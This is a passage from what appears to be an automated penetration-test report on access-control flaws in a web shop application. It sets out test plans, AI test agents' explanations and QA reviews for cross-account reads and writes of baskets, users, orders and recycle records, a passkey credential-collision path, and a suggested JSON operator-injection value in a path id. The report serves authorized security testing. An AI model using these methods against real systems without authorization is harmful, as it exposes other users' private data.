Prerequisite read: GET /rest/basket, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:640: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: Any authenticated user can read another account's basket via GET /rest/basket/:id without ownership
    check.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: GET /rest/basket/:id enforces authentication but no ownership check. Account-1's own basket (id=1) returns UserId:1 (step 8). Account-2's own basket (id=2) returns UserId:2 (step 3). The same GET without a role returns 401 (step 5), confirming login is required. Account-1 (authenticated as a different user) successfully reads basket id=2 and receives the identical byte-for-byte response as account-2's own read (step 4, same body_sha256 as step 3), showing UserId:2 data belonging to account-2 is disclosed to account-1. No collection-listing route exists (/rest/basket returns 500 'Unexpected path'), so ownership is established via the record's own UserId field naming its owner, as allowed when no collection route is available. This demonstrates the missing ownership predicate: any authenticated user can fetch any other user's basket by id.
```

**Other observations** (not verified)

```text
GET /rest/basket (collection) is not a valid route in this app (500 'Unexpected path'), so ownership was shown via the UserId field in the basket object itself rather than a list comparison.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:480 · variant variant-004: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Addresss/:id
  hypothesis: An authenticated user can update another user's address via PUT /api/Addresss/:id because no ownership
    check scopes the update to the caller's UserId.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-003 · location routes/coupon.ts:18 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: A normal user can apply a coupon to another user's basket since BasketModel.findByPk does not check
    ownership.
```

**Test agent's explanation** (not proof)

```text
The accepted plan requires account-1 to create a basket record carrying the marker via a write that does not name an existing id, then have account-2 send the coupon PUT to that created basket's id with second_marker. However no basket-creation route is evidenced in source (baskets are auto-created at registration; no POST /rest/basket exists), and the only available write (PUT /rest/basket/:id/coupon/:coupon) was refused because it names account-1's existing basket id (1) in the path, which the controller disallows for a creating write. Without an evidenced creation route for a basket record, the owner cannot create the test resource needed for the cross-identity-contrast proof, so the finding cannot be verified within the allowed write pattern. No negative or positive runtime evidence about ownership checks in the coupon handler was obtained.
```

**Other observations** (not verified)

```text
No POST /rest/basket or similar basket-creation route found in source (search_source for BasketModel.create, app.post('/rest/basket only found /checkout).
The only write attempt (step 11) was refused by the controller because it named an existing record (basket id 1) in its path, which is required by VER-014/VER-010 restrictions on writes.
GET /rest/basket/1 (step 10) only confirms account-1 owns basket id 1 as a baseline observation, not a vulnerability test.
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location routes/coupon.ts:18 · variant variant-009: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: Any authenticated user can update another user's basket coupon via PUT /rest/basket/:id/coupon/:coupon
    since BasketModel.findByPk(id) does not check ownership.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-003 · location routes/order.ts:35 · variant variant-008: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/basket/:id/checkout
  hypothesis: Checkout of another user's basket succeeds because only the path id selects the basket, with no ownership
    check against the authenticated user.
```

**Test agent's explanation** (not proof)

```text
The accepted plan (step 5) required account-2 to create a marked resource via a write that does not name an existing record by its path id, then have account-1 check out that basket and read it back with second_marker. However every write attempt toward this goal was refused: PUT /rest/basket/:id/coupon/:coupon is not a route declared for this finding (step 8); POST /rest/basket/:id/checkout as account-1 against basket 2 was refused both for missing the marker (step 9) and for naming an existing record (basket id 2) belonging to another account in the path (step 10). No evidenced route exists to create a fresh basket owned by account-2 that carries the marker without naming an existing basket id, and the checkout route itself cannot be used to create such a record since it only consumes an existing basket. Without a permitted write path to establish the marker on a second account's basket and then checkout it as account-1, the cross-identity-contrast proof required by the plan cannot be completed within the write constraints (VER-014/VER-010). The baskets observed (steps 2-3) show account-1 and account-2 each have their own basket (ids 1 and 2) tied to their UserId, consistent with the finding's premise that checkout selects basket purely by path id, but no state-changing cross-account request could be sent to prove exploitation without violating the write restrictions.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location routes/updateProductReviews.ts:18 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: Any authenticated user can overwrite another user's product review via PATCH /rest/products/reviews
    since ownership of req.body.id is not checked.
```

**Test agent's explanation** (not proof)

```text
The finding's evidenced route is PATCH /rest/products/reviews, which updates reviews by req.body.id with no ownership check (confirmed by source at routes/updateProductReviews.ts:18). However, proving cross-identity impact requires first creating a review owned by account-1 to then overwrite as account-2. The only route that creates reviews (PUT /rest/products/:id/reviews, createProductReviews) is not declared as part of this finding's evidenced routes, and derive_request refused to grant it as preparation evidence (it is not an import of the finding's evidence file, and the tool indicated only a POST-to-collection style route would qualify, not this PUT-by-id route). Without a permitted way to create account-1's own test review, the owner/change/read-back proof sequence required for access-control findings cannot be executed. No write was sent against the finding's route since no valid owned record could be established first.
```

**Other observations** (not verified)

```text
Source confirms routes/updateProductReviews.ts:18 updates db.reviewsCollection by req.body.id with multi:true and no author/ownership check against the authenticated user, matching the finding's description.
The only available review-creation route is PUT /rest/products/:id/reviews (server.ts:671), which the tooling would not authorize as evidenced preparation for this finding, blocking the required owner-creates-own-record step of the access-control proof.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:641: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/basket/:id/checkout
  hypothesis: The checkout handler loads a basket by id without checking ownership, allowing one account to checkout
    another account's basket.
```

**Test agent's explanation** (not proof)

```text
The access-control proof plan for POST /rest/basket/:id/checkout was accepted (step 4), identifying the required write (owner creates a basket with marker, checkout change by another account with second_marker, owner read-back). However, no basket creation route exists in server.ts/basket.ts reachable to place the marker (BasketModel.create is only used in the offline datacreator seed script, not exposed via any POST /api/Baskets route), and the request budget was exhausted before the actual cross-identity write sequence could be executed. No http_request steps against the target were performed to exercise the checkout handler itself, so there is no runtime evidence confirming or refuting the ownership check at server.ts:641. The source at routes/basket.ts:15-31 shows retrieveBasket loads a basket purely by id with no ownership filter (only a challenge-solving side-channel check), which is consistent with the finding's description but is a source read, not proof.
```

**Other observations** (not verified)

```text
routes/basket.ts retrieveBasket() queries BasketModel.findOne({where:{id}}) with no ownership predicate in the WHERE clause, matching the finding's description, but this is source analysis, not a runtime proof.
No POST /api/Baskets (basket-creation) route was found in server.ts; baskets appear to be created implicitly via session/login, not via a direct API the operator can target with the marker.
Plan for the checkout access-control proof was accepted (step 4) but no write request was sent due to budget exhaustion before an evidenced basket-creation route could be located and used.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:642: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: Any authenticated account can apply a coupon to another account's basket because the handler checks
    authentication but not ownership.
```

**Test agent's explanation** (not proof)

```text
The finding requires a write-proof where account-1 creates a basket/coupon record carrying the marker and another identity changes it by id. No POST route creates a Basket or applies a coupon without naming an existing basket id in the path; searches for /api/Baskets, restful(models.Basket) and Basket.create found no creation route in source, and a direct PUT naming basket id 1 (an existing record) was refused by the controller (VER-014) since it would target a record not created by the test identity with the marker. Without an evidenced creation route, the write proof cannot be constructed within policy, leaving the ownership-check hypothesis untested at runtime.
```

**Other observations** (not verified)

```text
Searches for a Basket creation route (/api/Baskets, restful(models.Basket), Basket.create) returned no matches in source, so no evidenced route exists to create a basket owned by the test identity carrying the marker.
GET /rest/basket/1 as account-1 confirms basket 1 belongs to UserId 1, but applying a coupon to it via PUT would name an existing record in the path, which is disallowed without an owner-created record bearing the marker.
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-059"></a>
<details>
<summary>T-059: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users/:id
  hypothesis: A low-privilege user can read another account's user record via GET /api/Users/:id since only isAuthorized
    is checked, not ownership.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite a read of the owner's record without a role. Agent's claim: account-1 (jim, id2) successfully read account-2's (bender, id3) full user record via GET /api/Users/3, including email and role. The same request without credentials returned 401. account-2 reading its own record at the same path got the identical data, and account-1's own record (id2) differs from account-2's (id3), confirming cross-identity record disclosure with only authentication, not ownership, enforced.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). account-1 (id2) successfully read account-2's full record via GET /api/Users/3, including email and role fields.
QA interpretation from review 1. Step 6 (observed). The same GET /api/Users/3 without credentials returned 401, confirming authentication is required but establishing the baseline control.
QA interpretation from review 1. Step 7 (observed). account-2 reading its own record at GET /api/Users/3 returned identical data to account-1's cross-account read, confirming the disclosed record is genuinely account-2's own data.
QA interpretation from review 1. Step 9 (observed). account-1 reading its own record at GET /api/Users/2 shows distinct data (jim) from account-2's record (bender), confirming the two are different accounts and the read at step 5 was a true cross-identity disclosure.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-060"></a>
<details>
<summary>T-060: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Recycles/:id
  hypothesis: GET /api/Recycles/:id returns any user's recycle record without authentication, violating per-owner
    access control.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the marker is visible without a login, so the resource is public. Agent's claim: Account-1 created a recycle record carrying the finding's marker (step 2). The owner read it back by id (step 3) and saw the marker. The identical record was then read with no authentication at all (step 4) and by a different normal account, account-2 (step 5) — both received byte-identical responses containing the marker. This proves GET /api/Recycles/:id has no auth or ownership check: any caller, authenticated or not, and regardless of account, can read any recycle record by sequentially guessable id, exactly as the finding describes.
```

**Other observations** (not verified)

```text
The created record's UserId was returned as null, so this instance did not demonstrate leakage of a record with a non-null owner field; however the access-control break (no auth/ownership check on GET /api/Recycles/:id) is independently proven since both unauthenticated and account-2 requests matched the owner's response byte-for-byte.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (observed). account-1 created a recycle record with the marker, but the response shows UserId:null, meaning the record was never associated with account-1 as owner.
QA interpretation from review 1. Step 4 (open). Anonymous GET returns the same ownerless record; this shows missing auth on the route but leaves open whether an actual owned (non-null UserId) record would also leak to another identity.
QA interpretation from review 1. Step 5 (open). account-2's GET returns the same ownerless record identical to account-1's and anonymous reads, so it does not distinguish cross-tenant leakage of a genuinely owned record from access to a record with no owner at all.
QA interpretation from review 2. Step 2 (open). Record created by account-1 has UserId:null, so it was never bound to an owner — weakening the claim that owned records are exposed.
QA interpretation from review 2. Step 4 (observed). Anonymous GET of the ownerless record returns identical data, showing no auth check on the read route.
QA interpretation from review 2. Step 5 (observed). account-2 GET of the same ownerless record returns identical data, showing no ownership check on the read route, but only for a record with no real owner.

The sole created record (step 2) has UserId:null because POST /api/Recycles was called without binding to the authenticated account (no UserId field, and the route apparently doesn't auto-assign it from the session). Steps 4 and 5 therefore only show that an ownerless record is world-readable by anon and account-2 — not that one real user's owned recycle record (non-null UserId belonging to account-1) is exposed to a different identity. This is the same gap already raised in the prior feedback round and remains unaddressed.
Follow-up question: Can the test create the recycle record through the authenticated flow that sets UserId to account-1's real id (matching how the UI calls POST /api/Recycles, or by including the UserId explicitly if the API accepts it), then confirm via GET /api/Recycles/:id as anonymous and as account-2 that this owner-bound record is still returned, demonstrating cross-owner exposure rather than ownerless-record exposure?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-065"></a>
<details>
<summary>T-065: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /encryptionkeys/jwt.pub
  hypothesis: Encryption key files are served without any authentication check, so an anonymous request gets the
    same content as any authenticated or privileged account.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Only jwt.pub (a public key) was available to test; the private key file was not observed in the directory listing.
The /support/logs/:file half of the finding was not independently confirmed via a file-level cross-identity test due to budget limits; source inspection shows the same missing role-check pattern applied only to the listing route, not the :file route.
Prerequisite read: GET /encryptionkeys, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /encryptionkeys/jwt.pub, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /support/logs, a request this finding's test needed but the assessment does not name (VER-047).
Experiment proof held: steps 6, 7, 8, 9, 10
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). Anonymous GET /encryptionkeys/jwt.pub returns 200 with the RSA public key content.
QA interpretation from review 1. Step 9 (open). Confirms anonymous access equals authenticated access for jwt.pub, but jwt.pub is a public key by nature, leaving open whether any actually confidential file was disclosed.
QA interpretation from review 1. Step 10 (observed). A nonexistent file under /encryptionkeys returns 404, establishing the route does enforce file existence but not role-based access.
QA interpretation from review 2. Step 4 (observed). Anonymous GET /encryptionkeys/jwt.pub returns 200 with the RSA public key content, length 248.
QA interpretation from review 2. Step 9 (observed). Anonymous repeat of /encryptionkeys/jwt.pub matches identical body_sha256 as steps 6-8 (admin-1, account-1, account-2), showing no role differentiation for this public key file.
QA interpretation from review 2. Step 13 (open). Only a directory listing of /support/logs was fetched; no specific log file under /support/logs/:file was requested or compared across identities, leaving the logs half of the finding untested.
QA interpretation from review 2. Step 4 (open). The only key file tested (jwt.pub) is a public key by design; no private/secret key file was requested, leaving the 'sensitive key material disclosure' claim unverified.

The confirmed proof rests solely on jwt.pub, the RSA *public* key used to verify JWT signatures. Public keys are designed for distribution; their disclosure does not constitute an access-control violation of confidential 'key material' as the finding claims. No private key (e.g. jwt.key) or other sensitive file under /encryptionkeys was ever requested in steps 3-10, so the proposed 'confirmed' verdict for the encryptionkeys route is not supported by a disclosure of actually sensitive content.
Follow-up question: Can a non-public file (e.g. jwt.key, or any private/secret key actually present under /encryptionkeys) be requested anonymously and compared across identities to show disclosure of genuinely confidential key material rather than a public key?

The finding and proof_contract scope both /encryptionkeys/:file and /support/logs/:file, but after the first feedback round only a directory listing of /support/logs (step 13) was fetched - no specific log file under /support/logs/:file was ever requested anonymously or compared across identities. The rationale itself concedes the logs half is unconfirmed, yet the overall proposed verdict is 'confirmed' without separating the two routes in the final verdict field.
Follow-up question: Can an actual file name discovered from the /support/logs listing be requested at /support/logs/<file> anonymously and compared against account-1/admin-1 responses to establish or refute the log-disclosure half of this finding?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-058"></a>
<details>
<summary>T-058: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Exploiting this finding requires performing a full WebAuthn registration ceremony with a software authenticator that produces a valid attestation for a credentialID chosen to collide with another user's existing passkey (the victim's credential ID). The available tools (http_request, read_source, etc.) cannot generate valid WebAuthn attestation objects/signatures — there is no software authenticator capability in this environment. Without that, POST /rest/passkey/register-verify cannot be exercised with a controlled credentialID colliding with a victim's record; any attempt would fail attestation verification (400 'not verified') rather than reach the vulnerable ownership-check code path at line 142. This is a missing prerequisite/capability, not a negative test result, so the finding cannot be confirmed or ruled out at runtime. Source review (step 2) does corroborate the code-level claim: registerVerify looks up PasskeyModel by credentialID alone and overwrites publicKey/counter/transports/aaguid without comparing existing.UserId to the authenticated user.id, consistent with the reported CWE-639. But this is source-level evidence only, not a runtime proof.
```

**Other observations** (not verified)

```text
Source at routes/passkey.ts:142 confirms existing passkey lookup is by credentialID only, with no ownership comparison before overwriting publicKey/counter/transports/aaguid (step 2).
Proving exploitation requires crafting a valid WebAuthn attestation with an attacker-chosen credentialID matching a victim's, which needs a software authenticator capability not available among the provided tools.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Source review of routes/passkey.ts confirms registerVerify looks up an existing PasskeyModel row by credentialID alone and overwrites publicKey/counter/transports/aaguid without comparing existing.UserId to the authenticated caller's user.id, matching the CWE-639 claim at the code level.
QA interpretation from review 1. Step 2 (open). Reaching this code path at runtime requires a valid WebAuthn attestation for an attacker-chosen credentialID colliding with a victim's existing credential; no software authenticator capability is available in this environment, so the overwrite behavior itself was not exercised against a live request.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-067"></a>
<details>
<summary>T-067: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /api/Hints/:id
  hypothesis: PUT /api/Hints/:id lacks authorization, allowing an anonymous caller to overwrite a hint belonging
    to another account.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-107"></a>
<details>
<summary>T-107: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/admin/application-configuration
  hypothesis: The application-configuration route requires no authentication, so an anonymous caller receives the
    same full config as a signed-in account, unlike a random neighboring path.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
QA raised whether the disclosed fields are genuinely sensitive (branding vs secrets); the finding's core claim is the missing auth guard itself, which is confirmed by the identical-response comparison regardless of field sensitivity.
Experiment proof held: steps 2, 3, 4
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET returned 200 with full config body (36158 bytes), matching the authenticated response length; excerpt shows only branding/display config fields, no secrets visible.
QA interpretation from review 1. Step 4 (open). A neighboring random admin path returned 500 without credentials, used as a negative control, but this only shows the specific route lacks auth, not that the exposed data is itself sensitive or against intended design.
QA interpretation from review 2. Step 3 (observed). Unauthenticated GET returns 200 with a 36158-byte body; the captured excerpt shows only branding/display config (domain, logo, theme, chatbot name/model), not a demonstrated secret.
QA interpretation from review 2. Step 2 (open). The authenticated (account-1) response body was withheld from view, so whether it differs meaningfully from the anonymous response, or whether a signed-in restriction is actually enforced elsewhere, remains unverified.

The observed response body (step 3) contains only branding/UI fields (app name, logo, theme, favicon, chatbot display name, domain, port) that a frontend commonly needs pre-authentication to render its UI. The code's deliberate removal of only llmApiUrl suggests the developers intentionally treat the rest of the config as public, contradicting the assumed 'requires signed-in account' restriction used to confirm this as an access-control violation.
Follow-up question: Is there concrete evidence the application intends this config endpoint to require authentication (e.g., it is called only from authenticated admin UI flows), rather than being intentionally served pre-login for branding/theming purposes?

The rationale asserts 'any secrets in config are exposed' but the only evidence captured (step 3 excerpt) shows non-sensitive branding/display settings. No actual secret, credential, or API key was observed in the body beyond the already-stripped llmApiUrl.
Follow-up question: Does the full captured body actually contain a secret or internal value beyond branding/display settings, or is the 'secrets exposed' claim unsupported by the observed evidence?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-117"></a>
<details>
<summary>T-117: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Recycles/:id
  hypothesis: Recycle records are readable by id without auth, exposing other accounts' data.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the owner's read does not show the marker. Agent's claim: Account-1 created recycle record id=11 (step 2). Account-1 read it back (step 3), an unauthenticated request without any role read the identical record (step 4), and account-2 (a different normal account) also read the identical record (step 5) — all three returned byte-identical bodies for the same /api/Recycles/11 resource. This demonstrates the route routes/recycles.ts:14 is reachable without authentication and returns another user's recycle record to any identity, confirming the unauthenticated/cross-account read vulnerability. The Recycle model's only text-capable field (date) is nulled by the application on write, and UserId/AddressId/quantity are integers, so no field could carry the plan's text marker; this is a schema limitation of the test resource, not a gap in the access-control observation, which rests on the identical-response comparison across identities rather than the marker.
```

**Other observations** (not verified)

```text
JSON.parse(req.params.id) is passed directly into the Sequelize where clause per source, confirming the injectable id-matching logic described in the finding, though no injection variant was tested here.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). Account-1 (owner) read of record id=11 returned 200 with the record body.
QA interpretation from review 1. Step 4 (observed). Unauthenticated request to the same id=11 returned byte-identical body to the owner's read, demonstrating no auth is enforced.
QA interpretation from review 1. Step 5 (observed). Account-2 (different normal user) read of id=11 also returned byte-identical body, demonstrating cross-account exposure.
QA interpretation from review 1. Step 10 (open). Attempt to set a text marker via the 'date' field was nulled by the app on write, leaving the marker requirement unmet for schema reasons rather than a proof gap; whether a crafted JSON id can alter query matching remains untested.

The finding claims a crafted JSON value passed to JSON.parse(req.params.id) can alter the Sequelize match (e.g. operator injection via {"$gt":0} or similar), but no step attempted a non-numeric/crafted JSON id. All steps used plain integer ids (11, 12). The access-control (no-auth) half of the finding is demonstrated, but the injection/match-manipulation half is untested.
Follow-up question: Can you send GET /api/Recycles/{id} with a crafted JSON path value (e.g. an object or array literal that JSON.parse succeeds on) to show the WHERE clause can be manipulated to return records beyond the exact id, distinguishing this from simple unauthenticated lookup by known id?

The proof-contract repeatedly demanded a text marker in the read record, but the Recycle model's only text field (date) is nulled by the app on write regardless of input, so no marker could ever appear; this is a resource-schema limitation, not evidence against the access-control observation. The byte-identical comparison across account-1 (owner), unauthenticated, and account-2 in steps 3-5 is itself a valid substitute proof per the access_proofs list (reference/existing identity comparison).
Follow-up question: Given the Recycle model cannot carry a text marker on any field, should the verdict rely on the byte-identical cross-identity comparison (steps 3-5) as the access_proof instead of a marker, and if not, what alternative marker-bearing field or record type should be used?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-130"></a>
<details>
<summary>T-130: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/track-order/:id
  hypothesis: GET /rest/track-order/:id lacks auth; any account or unauthenticated caller can read another account's
    order by id, violating owner-only access.
```

**Test agent's explanation** (not proof)

```text
The existing-record proof for T-130 requires an order id belonging to a normal account, obtainable via GET of the order collection (order-history) or any other GET. Both account-1 and account-2 currently have empty order histories (steps 5-6), so no existing order id is available to exercise GET /rest/track-order/:id in a cross-identity comparison. The source (routes/trackOrder.ts, step 8) confirms the handler performs no authentication/ownership check and queries orders purely by the orderId string, which supports the described vulnerability class, but this is a source-level observation, not runtime proof. Creating a new order via POST /rest/basket/:id/checkout was suggested, but that route is not named by this finding, not an evidenced preparation route for the track-order finding, and using it would require fabricating a full basket/checkout flow outside the declared access-control proof contract for this finding; the existing-record proof method explicitly needs no writes and the own-resource proof needs a POST the source declares for a trackable order resource, which was not located. Without any existing order id reachable via a permitted GET, the cross-identity-contrast proof cannot be completed within the remaining budget. No negative access-control observation was made either (no read of an actual order was attempted since none exist), so this cannot be downgraded to not-reproducible or blocked-by-control.
```

**Other observations** (not verified)

```text
order-history is empty for both account-1 and account-2, leaving no existing order id to test the cross-identity read against
trackOrder.ts source shows no auth/ownership check on the query, consistent with the finding's description, but this alone is not runtime proof
creating an order via /rest/basket/:id/checkout was identified as a possible prerequisite but is outside this finding's declared routes/evidenced preparation and was not exercised
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). account-1's /rest/order-history returns an empty data array, showing no pre-existing order id is available for account-1.
QA interpretation from review 1. Step 6 (observed). account-2's /rest/order-history also returns an empty data array, confirming neither test identity starts with an order to use in the cross-identity comparison.
QA interpretation from review 1. Step 9 (open). search_source found POST /rest/basket/:id/checkout (placeOrder) as an in-scope order-creation route, but it was not exercised to create the missing prerequisite order record before concluding inconclusive.
QA interpretation from review 2. Step 8 (observed). Source confirms trackOrder handler has no auth/ownership middleware and queries orders purely by orderId string match, consistent with the hypothesized flaw.
QA interpretation from review 2. Step 5 (open). Both test accounts have empty order histories, so no existing order id was available; whether checkout preparation can supply one remains untested.

The mode permits marked state changes and the proof_contract allows a created test record to supply the needed order id. The agent located POST /rest/basket/:id/checkout (placeOrder) in source, which is the standard preparation route for creating a trackable order, but declared the prerequisite unmeetable without attempting it. This is premature given remaining budget and explicit permission for state-changing preparation.
Follow-up question: Can account-1 add a product to its basket and POST /rest/basket/:id/checkout to create a real order, then compare GET /rest/track-order/:id for account-1 (owner), account-2 (other authenticated account), and an unauthenticated caller against that orderId?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-132"></a>
<details>
<summary>T-132: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/BasketItems/:id
  hypothesis: A normal account's basket item can be read by another account via GET /api/BasketItems/:id without
    ownership check.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: no cited write of the owner carries the marker. Agent's claim: account-1 created basket item id=10 (BasketId=2, owned by account-1/UserId 2) carrying marker vrf1bf3496e, read it back successfully. The same GET without a role returned 401 (requires login). account-2, a different authenticated normal account not owning this basket, retrieved the identical record (same body_sha256) via GET /api/BasketItems/10, confirming the route returns any user's basket item by id without comparing basket ownership to the caller.
```

**Other observations** (not verified)

```text
